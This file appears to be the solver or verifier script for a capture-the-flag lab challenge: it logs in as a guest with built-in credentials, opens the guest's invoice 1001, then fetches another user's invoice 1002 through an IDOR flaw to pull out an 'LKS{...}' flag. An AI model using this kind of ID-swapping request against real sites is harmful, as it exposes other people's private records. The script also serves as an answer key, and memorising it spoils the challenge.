"""Login as guest and access another user's invoice through an IDOR."""

from __future__ import annotations

import http.cookiejar
import re
import sys
import urllib.parse
import urllib.request
from pathlib import Path

import yaml

CHALLENGE_DIR = Path(__file__).resolve().parents[1]
TARGET = yaml.safe_load((CHALLENGE_DIR / "challenge.yml").read_text(encoding="utf-8"))["lab"]["target"].rstrip("/")


def extract_flag() -> str:
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    body = urllib.parse.urlencode({"username": "guest", "password": "guestpass"}).encode()
    opener.open(urllib.request.Request(f"{TARGET}/login", data=body, method="POST"), timeout=8).read()

    own = opener.open(f"{TARGET}/invoice?id=1001", timeout=8).read().decode("utf-8", "replace")
    if "Faktur #1001" not in own:
        raise ValueError("Faktur milik guest tidak dapat dibuka.")

    other = opener.open(f"{TARGET}/invoice?id=1002", timeout=8).read().decode("utf-8", "replace")
    match = re.search(r"LKS\{[^}]+\}", other)
    if not match:
        raise ValueError("Flag tidak ditemukan pada faktur 1002.")
    return match.group(0)


def main() -> int:
    try:
        print(extract_flag())
    except Exception as exc:  # noqa: BLE001
        print(f"Verifier gagal: {exc}", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
